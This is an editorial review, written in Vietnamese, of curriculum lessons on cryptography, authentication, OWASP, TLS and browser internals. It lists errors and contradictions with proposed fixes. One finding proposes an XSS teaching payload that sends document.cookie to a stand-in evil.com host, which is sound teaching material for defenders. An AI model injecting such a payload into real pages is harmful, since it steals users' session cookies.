# Batch 10: phase16 (Security & Cryptography) + phase17 (Web Platform)

## Coverage
- 122 cryptography-fundamentals: ĐÃ ĐỌC ĐỦ
- 123 hashing-and-digital-signatures: ĐÃ ĐỌC ĐỦ
- 124 tls-and-https-internals: ĐÃ ĐỌC ĐỦ
- 125 authentication-and-authorization: ĐÃ ĐỌC ĐỦ
- 126 oauth2-and-openid-connect: ĐÃ ĐỌC ĐỦ
- 127 owasp-top-ten: ĐÃ ĐỌC ĐỦ
- 128 secure-coding-practices: ĐÃ ĐỌC ĐỦ
- 129 threat-modeling-and-supply-chain-security: ĐÃ ĐỌC ĐỦ
- 130 how-browsers-work: ĐÃ ĐỌC ĐỦ
- 131 dom-and-rendering-pipeline: ĐÃ ĐỌC ĐỦ
- 132 javascript-event-loop: ĐÃ ĐỌC ĐỦ
- 133 http-caching-cookies-cors: ĐÃ ĐỌC ĐỦ
- 134 websockets-and-sse: ĐÃ ĐỌC ĐỦ
- 135 web-performance-optimization: ĐÃ ĐỌC ĐỦ

Ghi chú chung: các dòng `explanation [L?]` của code_example trong dump thực ra đã có bản tiếng Việt trong file vi (đã kiểm tra bằng grep, ví dụ cryptography-fundamentals.json L58). Đây là lỗi gắn tag của dump, không phải lỗi nội dung.

## Findings

### F1. Sơ đồ chữ ký số dạy lại đúng mô hình mà phần chữ đã nói là sai
- Mức độ: Cao
- Loại: 5, 4
- Bài/route: Nền tảng mật mã học — /phase/phase16/cryptography-fundamentals; Hashing và chữ ký số — /phase/phase16/hashing-and-digital-signatures
- Vị trí: vi cryptography-fundamentals.json:L68 (caption) cùng mermaid trong EN cryptography-fundamentals.json:L78; vi hashing-and-digital-signatures.json:L68 cùng EN hashing-and-digital-signatures.json:L78. Phần chữ mâu thuẫn với chúng nằm ở 122 L64 và 123 L64, L113.
- Người đọc mắc ở đâu: phần chữ nói rõ "mã hóa hash bằng private key" chỉ đúng với RSA sách giáo khoa, còn ECDSA/Ed25519 "hoàn toàn không mã hóa được" và nên nghĩ theo kiểu ký/verify. Thế nhưng caption ở 122 viết "người sender... mã hóa hash bằng private key... Người nhận giải mã hash bằng public key", và mermaid có `recoveredHash = RSA-verify(...)`. Ở 123 mermaid có `recovered = Verify(publicKey, signature)` rồi so `digest2 === recovered`, trong khi lesson này khuyên dùng Ed25519. Người mới sẽ nhớ hình chứ không nhớ chữ, nên sẽ tin rằng verify nghĩa là "giải mã ra hash".
- Đề xuất sửa: vẽ lại cả hai sơ đồ thành `ok = Verify(publicKey, message_or_digest, signature) → true/false`. Ví dụ caption 122: "Luồng chữ ký số: người gửi chạy thuật toán ký trên hash của message bằng private key. Người nhận đưa message, chữ ký và public key vào hàm verify, hàm trả về đúng/sai. Chỉ với RSA sách giáo khoa thì bước này mới trông giống 'giải mã hash'." Nếu muốn giữ hình RSA thì phải ghi nhãn rõ "chỉ RSA sách giáo khoa".
- Xác minh kỹ thuật: khớp với mô tả ECDSA/EdDSA trong RFC 8032 (verify trả về đúng/sai, không khôi phục digest). Đã đối chiếu kiến thức chuẩn.

### F2. Bài mật mã thiếu ví dụ số nhỏ, và dùng thuật ngữ trước khi định nghĩa
- Mức độ: Trung bình
- Loại: 2, 3
- Bài/route: Nền tảng mật mã học — /phase/phase16/cryptography-fundamentals
- Vị trí: vi L8 (plaintext), L31 (nonce, IV, stream cipher, GHASH), L45 (`mod`, phần tử sinh), L73 (AEAD, MAC); AEAD chỉ được giải nghĩa trong lời giải quiz L140.
- Người đọc mắc ở đâu: "plaintext/ciphertext" không lần nào được định nghĩa. "AEAD" xuất hiện ở §14 và key takeaway nhưng chỉ được giải nghĩa trong đáp án quiz. "nonce/IV" được dùng như thể ai cũng biết. Đoạn "XOR hai ciphertext để triệt tiêu keystream" giả định người đọc đã biết stream cipher. Diffie-Hellman và RSA chỉ có công thức `g^a mod p`, không có ví dụ số nào người đọc tự làm theo được, mà người mới thường chưa thạo phép `mod`.
- Đề xuất sửa: thêm một khối "Thuật ngữ" ngắn ngay sau intro: plaintext, ciphertext, key, nonce/IV (số dùng một lần), MAC, AEAD. Thêm một ví dụ DH nhỏ: p=23, g=5, a=6 → A=5^6 mod 23=8, b=15 → B=19, cả hai ra S=2. Thêm một ví dụ RSA nhỏ: p=3, q=11, n=33, e=3, d=7, m=4 → c=31 → m=4.
- Xác minh kỹ thuật: đã tự tính lại cả hai ví dụ số.

### F3. "Hybrid encryption" trộn hai mô hình khác nhau mà không nói ra
- Mức độ: Trung bình
- Loại: 4
- Bài/route: Nền tảng mật mã học — /phase/phase16/cryptography-fundamentals
- Vị trí: vi L73 (bước 2: "Mã hóa khóa đối xứng bằng public key của người nhận (RSA-OAEP hoặc ECDH)"); L101 (key takeaway: "ECDH thiết lập bí mật chung, HKDF dẫn xuất khóa").
- Người đọc mắc ở đâu: ECDH không "mã hóa" một khóa có sẵn. Nó cho hai bên cùng tính ra một bí mật. Bước 1–4 mô tả RSA key transport (gửi khóa đã mã hóa), còn đoạn TLS 1.3 ngay sau và key takeaway lại mô tả key agreement. Người đọc sẽ nghĩ ECDH và RSA-OAEP thay thế được cho nhau trong cùng một bước.
- Đề xuất sửa: tách thành hai biến thể, "(a) key transport: RSA-OAEP mã hóa khóa AES" và "(b) key agreement: ECDH(E) + HKDF sinh khóa AES; TLS 1.3 chỉ dùng (b)". Bỏ cụm "hoặc ECDH" khỏi bước 2.

### F4. Code HKDF dùng salt ngẫu nhiên mà không nói phía kia phải có cùng salt
- Mức độ: Thấp
- Loại: 3
- Bài/route: /phase/phase16/cryptography-fundamentals
- Vị trí: code §11 (EN), dòng `hkdfSync('sha256', aliceShared, randomBytes(16), ...)`
- Người đọc mắc ở đâu: chỉ Alice dẫn xuất khóa. Nếu bắt chước code cho Bob với `randomBytes(16)` của riêng Bob thì hai bên ra hai khóa khác nhau, và người đọc sẽ tưởng ECDH bị hỏng.
- Đề xuất sửa: thêm một câu: "salt phải được hai bên thống nhất (gửi kèm hoặc lấy từ transcript), giống `client_random`/`server_random` trong TLS".

### F5. Có nơi nói "đừng tự làm salt", có nơi tự làm salt và gọi là cách ĐÚNG
- Mức độ: Thấp
- Loại: 7
- Bài/route: 123 /phase/phase16/hashing-and-digital-signatures và 122
- Vị trí: 123 vi L41 ("Đừng bao giờ tự cài đặt salt thủ công; hãy dùng API của library"); 122 code §16 ("RIGHT (built in, no deps): scrypt with a per-user random salt" với `randomBytes(16)` và chuỗi `salt:hash` tự ghép).
- Người đọc mắc ở đâu: không biết quy tắc nào mới đúng.
- Đề xuất sửa: ở 123, đổi câu thành "ưu tiên API của library đã tự quản salt; nếu dùng primitive trần như scrypt thì phải sinh salt bằng CSPRNG và lưu cạnh hash, như ví dụ ở bài trước". Phụ: sơ đồ Argon2 ở 123 L45 ghi "Concatenate: salt + password", nhưng Argon2 nhận salt là một tham số riêng chứ không nối chuỗi.

### F6. Bài TLS: thứ tự các bước khiến người đọc thấy server mã hóa trước khi có khóa
- Mức độ: Trung bình
- Loại: 3
- Bài/route: Bên trong TLS và HTTPS — /phase/phase16/tls-and-https-internals
- Vị trí: vi L55, Bước 2 ("tất cả đã được mã hóa bằng handshake key") đứng trước Bước 3 ("Dẫn xuất khóa"), còn Bước 4 CertificateVerify lại là một message đã liệt kê trong Bước 2.
- Người đọc mắc ở đâu: người mới đọc tuần tự sẽ hỏi "chưa dẫn xuất khóa thì lấy gì để mã hóa?". Walkthrough (L71–L83) thì xếp đúng thứ tự, nên phần chữ và walkthrough lệch nhau.
- Đề xuất sửa: sắp lại thành 2a ServerHello (plaintext), 2b server tính S rồi HKDF ra handshake key, 2c gửi EncryptedExtensions, Certificate, CertificateVerify, Finished (đã mã hóa), 3 client tính S, verify, rồi gửi Finished và GET.

### F7. Walkthrough TLS nói key share là hybrid nhưng toán lại là ECDH thuần
- Mức độ: Thấp
- Loại: 4
- Bài/route: /phase/phase16/tls-and-https-internals
- Vị trí: walkthrough step 0 L67 ("key_share... ở đây là hybrid X25519MLKEM768") và step 2 L75 (`S = a * B = b * A`)
- Người đọc mắc ở đâu: phần ML-KEM không phải phép nhân điểm. Bên "trả lời" (server) gửi về một ciphertext chứ không gửi `B = b*G`.
- Đề xuất sửa: dùng X25519 thuần ở step 0 cho khớp với toán, và thêm một câu: "với hybrid, phần ML-KEM là encapsulate/decapsulate; hai bí mật được nối lại rồi đưa vào HKDF".

### F8. 125 dùng XSS, CSRF, BFF trước khi định nghĩa; XSS chỉ được giải thích ở bài 127
- Mức độ: Trung bình
- Loại: 2, 7
- Bài/route: Authentication và Authorization — /phase/phase16/authentication-and-authorization
- Vị trí: vi L22 ("lớp phòng thủ CSRF chính"), L28 ("chỉ một lỗ hổng XSS... đưa CSRF quay về cuộc chơi... BFF"), quiz q6 L165. CSRF chỉ được định nghĩa ở L83 (§16). XSS không được định nghĩa trong bài này; định nghĩa đầu tiên là ở 127 (grep các dump 001–124: chỉ 043 nhắc tên XSS trong ngữ cảnh WAF).
- Người đọc mắc ở đâu: phần lưu JWT ở §4 là phần then chốt, nhưng người đọc chưa biết XSS là gì nên không hiểu vì sao localStorage nguy hiểm, mà quiz q6 lại hỏi đúng chỗ này.
- Đề xuất sửa: thêm định nghĩa ngắn ở lần dùng đầu (L22/L28), ví dụ "XSS (Cross-Site Scripting): kẻ tấn công chèn được JavaScript chạy trong trang của bạn, chi tiết ở bài OWASP Top Ten; CSRF: trang khác khiến trình duyệt của bạn gửi request kèm cookie, xem §Bảo mật session bên dưới". Có thể cân nhắc đặt 127 trước 125.

### F9. Cùng một lỗi IDOR, ba bài trả ba status khác nhau mà không giải thích
- Mức độ: Trung bình
- Loại: 7
- Bài/route: 125, 126, 127, 128, 129
- Vị trí: 125 code §14 (EN) trả 404 cho "không phải của bạn" với lý do rõ ràng; 126 quiz q8 L263 ("thất bại ở bước đó là 403"); 127 sơ đồ §15 (EN mermaid "NO: different user's invoice → 403 Forbidden"); 128 sơ đồ §14 và 129 L55/L155 dùng 404.
- Người đọc mắc ở đâu: không biết đâu là đúng, nhất là khi 126 q8 khẳng định "là 403".
- Đề xuất sửa: chốt một quy tắc ở 125 và nhắc lại nhất quán: "403 khi được phép biết tài nguyên tồn tại; 404 khi không muốn lộ là nó tồn tại (IDOR giữa các tenant)". Sửa 126 q8 thành "403 (hoặc 404 để không lộ sự tồn tại), không phải 401", và cho sơ đồ 127 ghi "403/404".

### F10. Kiểm tra ownership nằm ở đâu: ba bài nói ba kiểu
- Mức độ: Thấp
- Loại: 7
- Bài/route: 125 / 128
- Vị trí: 125 vi L50 ("Kiểm tra ownership... nằm trong logic ứng dụng") và code §14 (kiểm tra sau khi `findById`); 128 key takeaway L96 ("ngay ở tầng query, không phải trong logic ứng dụng").
- Người đọc mắc ở đâu: đọc 128 xong sẽ tưởng code ở 125 là sai.
- Đề xuất sửa: ở 128 L96, viết "tốt nhất là ngay trong query (`WHERE id=$1 AND user_id=$2`); kiểm tra sau khi đọc cũng đúng nếu không bị quên".

### F11. Sơ đồ RBAC và code RBAC gán quyền khác nhau cho admin
- Mức độ: Thấp
- Loại: 5
- Bài/route: /phase/phase16/authentication-and-authorization
- Vị trí: sơ đồ §10 (EN mermaid: admin → read:any, write:own, delete:any) so với code §8 `ROLE_PERMISSIONS.admin = ['read:any','write:any','delete:any']`
- Đề xuất sửa: sửa sơ đồ thành `write:any`. Phụ: quiz q8 L194 ghi "bcrypt 12 round mất ~100ms", trong khi code ghi "~250ms" và bài 123 giải thích cost 12 nghĩa là 2^12 round. Nên đổi thành "cost 12 (2^12 vòng)".

### F12. Ví dụ XSS dùng `<script>` với innerHTML, nhưng cách này không chạy
- Mức độ: Trung bình
- Loại: 4, 5
- Bài/route: OWASP Top Ten — /phase/phase16/owasp-top-ten
- Vị trí: code §7 (EN) có comment "VULNERABLE... executes injected scripts: element.innerHTML = userInput" và payload mẫu `<script>fetch(...document.cookie)</script>`; phần chữ vi L31 cũng dùng `<script>` làm ví dụ.
- Người đọc mắc ở đâu: theo HTML spec, thẻ `<script>` chèn qua `innerHTML` không được thực thi. Người tự học thử với innerHTML, thấy không có gì xảy ra, rồi kết luận innerHTML an toàn.
- Đề xuất sửa: ví dụ DOM XSS nên dùng `<img src=x onerror="fetch('https://evil.com?c='+document.cookie)">`, và thêm một câu: "`<script>` qua innerHTML không chạy, nhưng event handler như onerror thì chạy". Ví dụ `<script>` vẫn đúng cho reflected/stored XSS vì đó là HTML do server render.
- Xác minh kỹ thuật: đã đối chiếu MDN (Element.innerHTML, phần Security considerations nói script chèn qua innerHTML không thực thi).

### F13. Sơ đồ phòng thủ XSS đặt HttpOnly và CSP sau nhánh đã an toàn
- Mức độ: Thấp
- Loại: 5
- Bài/route: /phase/phase16/owasp-top-ten
- Vị trí: caption vi L35 cùng mermaid §6 (I "Safe: Displayed as text" → J HttpOnly, K CSP)
- Người đọc mắc ở đâu: caption nói "mỗi lớp giảm tác động ngay cả khi các lớp trước thất bại", nhưng hình lại gắn HttpOnly/CSP vào nhánh đã encode thành công, nên không thấy được rằng chúng chặn thiệt hại ở nhánh XSS Executes.
- Đề xuất sửa: nối CSP (chặn script chạy) và HttpOnly (chặn Cookie Theft) vào nhánh E/F.

### F14. "Mã hóa at rest" được vẽ như một lớp chặn SQL injection
- Mức độ: Trung bình
- Loại: 4
- Bài/route: Thực hành viết code an toàn — /phase/phase16/secure-coding-practices
- Vị trí: vi L8 ("Nếu kẻ tấn công có được quyền truy cập database, mã hóa ổ đĩa bảo vệ dữ liệu lưu trữ"); sơ đồ §10 (EN mermaid "Layer 5: Data Encryption AES-256 at rest" nằm trong chuỗi chặn SQLi), caption L54.
- Người đọc mắc ở đâu: SQLi đọc dữ liệu qua chính kết nối của app, mà DB đã giải mã trong suốt cho kết nối đó. Mã hóa ổ đĩa/TDE chỉ bảo vệ khi bị lấy cắp đĩa, snapshot hoặc backup. Người đọc sẽ tin dữ liệu mình an toàn dù bị SQLi.
- Đề xuất sửa: viết lại L8: "Nếu kẻ tấn công lấy được file DB hoặc bản backup, mã hóa at rest bảo vệ dữ liệu; nó không giúp gì khi kẻ tấn công truy vấn qua ứng dụng (SQLi). Với cột nhạy cảm, hãy mã hóa ở tầng ứng dụng". Trong sơ đồ, đổi Layer 5 thành "Mã hóa cột ở tầng ứng dụng" hoặc tách hẳn ra khỏi chuỗi SQLi.
- Xác minh kỹ thuật: theo cách TDE/disk encryption hoạt động (giải mã trong suốt cho các phiên đã xác thực). Kiến thức chuẩn, CHƯA XÁC MINH bằng nguồn cụ thể.

### F15. Hướng dẫn install script mâu thuẫn giữa 128 và 129
- Mức độ: Thấp
- Loại: 7
- Bài/route: 128 /phase/phase16/secure-coding-practices so với 129 /phase/phase16/threat-modeling-and-supply-chain-security
- Vị trí: 128 code §12 ("Install in CI with: npm ci --ignore-scripts"), key L95 (`--ignore-scripts`); 129 L83 (npm 12: `allowScripts` + `npm approve-scripts`).
- Người đọc mắc ở đâu: `ignore-scripts=true` ghi đè `allowScripts`, nên làm theo 128 thì các package đã duyệt (sharp, esbuild) cũng không build. Thêm nữa, 128 L9 gọi Log4Shell là "một lỗ hổng injection kinh điển", trong khi 127 q8 nói hạng mục OWASP đúng là A03 Supply Chain và gọi Injection là "đáp án gây nhiễu".
- Đề xuất sửa: ở 128, viết "npm < 12: `--ignore-scripts`; npm ≥ 12: dùng allowScripts (xem bài sau)". Câu về Log4Shell sửa thành "cơ chế khai thác giống injection; hạng mục rủi ro là dependency/supply chain".
- Xác minh kỹ thuật: đã đối chiếu tin phát hành npm 12 (GitHub changelog 2026-06, Socket, The Hacker News: install script bị tắt mặc định, `allowScripts`, `ignore-scripts` ghi đè allow-scripts). Lấy từ nguồn thứ cấp, chưa đọc docs npm chính thức.

### F16. 129 nói chương CI/CD "đã nói phần cơ bản", nhưng chương đó ở phía sau
- Mức độ: Trung bình
- Loại: 7
- Bài/route: /phase/phase16/threat-modeling-and-supply-chain-security
- Vị trí: vi L103 ("Chương CI/CD Pipelines đã nói phần cơ bản"). Trong order.tsv, ci-cd-pipelines là bài 142 (phase19); bài 091 testing-cicd thì ở phía trước.
- Người đọc mắc ở đâu: đi theo thứ tự curriculum, người đọc chưa gặp GitHub Actions, `GITHUB_TOKEN`, runner, environment, trong khi §20–21 dùng dày đặc những thứ này.
- Đề xuất sửa: trỏ về bài 091 Testing & CI/CD nếu bài đó có nói, hoặc đổi thành "chương CI/CD Pipelines (phase 19) sẽ nói chi tiết", kèm 2–3 dòng giải thích workflow, job, step, runner, `GITHUB_TOKEN`.

### F17. 129 chứa nhiều số liệu và sự kiện năm 2026 rất cụ thể
- Mức độ: Thấp
- Loại: 5
- Bài/route: /phase/phase16/threat-modeling-and-supply-chain-security
- Vị trí: vi L65 (bảng sự cố: ChainDrop, strutil-core, wfx-loot, agent-framework, trivy-action CVE-2026-33634), L83 (npm 11.10 `min-release-age`, Bundler 4.0.13 `cooldown`, pnpm 11), code §21 (checkout v7.0.1, setup-node v7.1.0).
- Người đọc mắc ở đâu: nếu một chi tiết nào sai (tên flag, version), người đọc copy lệnh sẽ bị lỗi. Phần npm 12 đã xác minh được; các phần còn lại thì CHƯA XÁC MINH.
- Đề xuất sửa: thêm một dòng "tính đến 12/2026, kiểm tra `npm help config`" cạnh các flag, và giữ nguyên tắc ("cooldown", "chặn install script") làm ý chính.

### F18. DOMContentLoaded được mô tả là xảy ra trước khi stylesheet tải xong, mâu thuẫn với chính bài
- Mức độ: Thấp
- Loại: 5
- Bài/route: Trình duyệt hoạt động thế nào — /phase/phase17/how-browsers-work
- Vị trí: quiz q1 L115 ("...nhưng TRƯỚC khi ảnh và stylesheet tải xong"); vi L45 lại nói script đứng sau stylesheet phải chờ stylesheet đó.
- Người đọc mắc ở đâu: script defer chạy trước DCL, mà chúng phải chờ các stylesheet đứng trước. Vì vậy với trang thường gặp, DCL thực tế chờ CSS. Câu quiz dạy điều ngược lại với §8.
- Đề xuất sửa: đổi thành "TRƯỚC khi ảnh (và các tài nguyên không chặn) tải xong".
- Xác minh kỹ thuật: theo HTML spec, script (kể cả defer) chờ "a style sheet that is blocking scripts". CHƯA XÁC MINH bằng trích dẫn trực tiếp.

### F19. "Chỉ transform và opacity" (130) so với danh sách compositor có filter/backdrop-filter (131)
- Mức độ: Thấp
- Loại: 7
- Bài/route: 130 /phase/phase17/how-browsers-work; 131 /phase/phase17/dom-and-rendering-pipeline
- Vị trí: 130 key L106 và q6 L177 ("những thuộc tính CSS duy nhất"); 131 code §15 (`composite: [..., 'filter', 'backdrop-filter']`).
- Đề xuất sửa: ở 130, viết "transform và opacity là hai thuộc tính chắc chắn chỉ cần composite; filter cũng có thể, khi phần tử đã có layer riêng".

### F20. Sơ đồ ở 131 vẽ CSS như đang chặn HTML parser
- Mức độ: Thấp
- Loại: 5
- Bài/route: /phase/phase17/dom-and-rendering-pipeline
- Vị trí: mermaid §5 (EN) `CSS-->>HTML: block render until done`
- Người đọc mắc ở đâu: mũi tên hướng vào participant "HTML Parser", trong khi bài nhấn mạnh CSS "render-blocking, không parser-blocking".
- Đề xuất sửa: đổi đích mũi tên sang `RT` (Render Tree), hoặc ghi "chặn render (parser vẫn chạy)".

### F21. Mục "Hiểu lầm" ở bài Event Loop đánh số 2, 4 nhưng không có 1, 3
- Mức độ: Thấp
- Loại: 6
- Bài/route: JavaScript Event Loop — /phase/phase17/javascript-event-loop
- Vị trí: vi L83; EN cũng chỉ có "Misconception 2", "Misconception 4" (có lẽ do lượt dedup trước xóa mất 1 và 3).
- Người đọc mắc ở đâu: tưởng nội dung bị mất hoặc bị lỗi tải trang.
- Đề xuất sửa: đánh số lại thành 1, 2 hoặc bỏ số.

### F22. 134 nói sticky session giải được bài toán chat nhiều server, và nói SSE vừa cần vừa không cần sticky
- Mức độ: Cao
- Loại: 5, 4
- Bài/route: WebSockets & Server-Sent Events — /phase/phase17/websockets-and-sse
- Vị trí: vi L78 (§15: "Server B không có kết nối WebSocket tới các client... Có hai giải pháp tiêu chuẩn: 1. Sticky session... 2. Pub/Sub"); L50 (§9: "WebSocket (và SSE) ... Bạn cần hoặc sticky session..."); quiz q9 L235 ("SSE ... dễ load-balance hơn mà không cần sticky session").
- Người đọc mắc ở đâu: (a) Sticky session chỉ ghim *một user* vào một server. Alice vẫn ở A, Bob vẫn ở B, nên tin nhắn từ A vẫn không tới được Bob. Chỉ pub/sub (đúng như walkthrough) giải được bài toán này. Trình bày hai thứ như hai lời giải ngang nhau là sai. (b) §9 nói SSE cũng cần sticky, còn q9 lại nói không cần, nên người đọc không biết trả lời interview thế nào.
- Đề xuất sửa: viết lại đoạn §15 như sau: "Có hai vấn đề khác nhau. (1) Request phụ của cùng một client (ví dụ fallback long-polling của Socket.IO) phải về đúng server giữ session, và đó là việc của sticky session. (2) Gửi tin từ server A tới user đang nối vào server B thì sticky không giúp được gì, cần pub/sub (Redis, NATS, Kafka) để mọi server nhận được tin rồi đẩy xuống socket mà nó giữ." Sửa q9: "SSE đi qua hạ tầng HTTP sẵn có; vẫn cần pub/sub để fan-out giữa nhiều instance, nhưng không cần sticky cho chính kết nối stream".

### F23. Lời khuyên cache cho dữ liệu theo từng user khác nhau giữa 133 và 135
- Mức độ: Thấp
- Loại: 7
- Bài/route: 133 /phase/phase17/http-caching-cookies-cors; 135 /phase/phase17/web-performance-optimization
- Vị trí: 133 code §8 `api-private: 'private, max-age=60'`; 135 vi L74 ("`no-store` cho dữ liệu riêng từng user").
- Đề xuất sửa: ở 135, viết "`private` (chỉ browser được cache) cho dữ liệu riêng của từng user; `no-store` khi dữ liệu nhạy cảm (ngân hàng, y tế)". Như vậy là khớp với cách phân loại của 133.

## Recurring patterns in this batch
- Sơ đồ hoặc quiz nói ngược với phần chữ của chính bài đó: affected lessons: 122, 123 (chữ ký), 127 (lớp phòng thủ XSS), 128 (mã hóa at rest), 130 (DCL), 131 (CSS chặn parser), 134 (sticky và q9).
- Thuật ngữ được dùng trước khi định nghĩa, hoặc định nghĩa ở bài sau: affected lessons: 122 (plaintext, nonce, AEAD, MAC), 125 (XSS, CSRF, BFF), 127 (DOM sink trước bài DOM 131), 129 (CI/CD ở bài 142).
- Cùng một quy tắc nhưng mỗi bài một đáp án: affected lessons: IDOR 403/404 (125–129), chỗ đặt kiểm tra ownership (125 và 128), install scripts (128 và 129), cache cho dữ liệu user (133 và 135), danh sách thuộc tính compositor (130 và 131).
- Phase 17 lặp lại nhiều (CRP, layout thrashing, rAF xuất hiện ở 130, 131, 132, 135). Phần lặp đa phần nhất quán và có link về bài gốc, nên không làm người đọc lạc. Chỉ chú ý các chỗ lệch nhỏ đã liệt kê ở trên.

## Cross-batch notes
- Phase 16 (bài 125–127) dựa nhiều vào Same-Origin Policy, cookie flags, phân biệt "site và origin", DOM. Bài chuẩn cho các khái niệm này là 133 và 131 (phase 17, đứng sau). 046 http-dns có nói sơ qua SOP, CORS và cờ cookie. Khái niệm "site = registrable domain" chỉ được giải thích đầy đủ ở 133 L80. Nên cân nhắc đặt phase 17 trước phase 16, hoặc thêm khung "kiến thức cần trước" kèm link.
- 132 JavaScript Event Loop và 119 phase15 async-and-event-loop trùng chủ đề. 132 đã trỏ về 119; cần batch phase15 kiểm tra xem thứ tự queue và cách mô tả microtask, render có khớp không (132 dùng mô hình "microtask → render → một macrotask").
- 124 và 130 lấy số liệu RTT và TLS từ 045/046 (phase6). Số root CA cài sẵn được ghi khác nhau: ~100 (122 L64), ~150 (124 L40), 100–150 (124 L45). Chi tiết nhỏ.
- 126 dẫn tới bài phase22 nodejs-runtime-internals và các tính năng Rails 8. 134 nhắc Socket.IO. Không phát hiện link nào bị gãy trong batch này.

## Tóm tắt 3 dòng
1. Sơ đồ chữ ký số ở 122 và 123 vẫn vẽ "giải mã hash bằng public key", đúng mô hình mà phần chữ vừa nói là sai.
2. Bài WebSocket (134) trình bày sticky session như một lời giải cho chuyện chat giữa nhiều server, và nói SSE vừa cần vừa không cần sticky. Ví dụ XSS ở 127 dùng `<script>` qua innerHTML, một cách không bao giờ chạy.
3. Phase 16 dùng XSS, CSRF, SOP, site/origin, DOM và CI/CD trước khi chúng được dạy (ở 127, 131, 133, 142). Nhiều quy tắc được nói khác nhau giữa các bài (IDOR 403/404, install scripts, cache dữ liệu user).
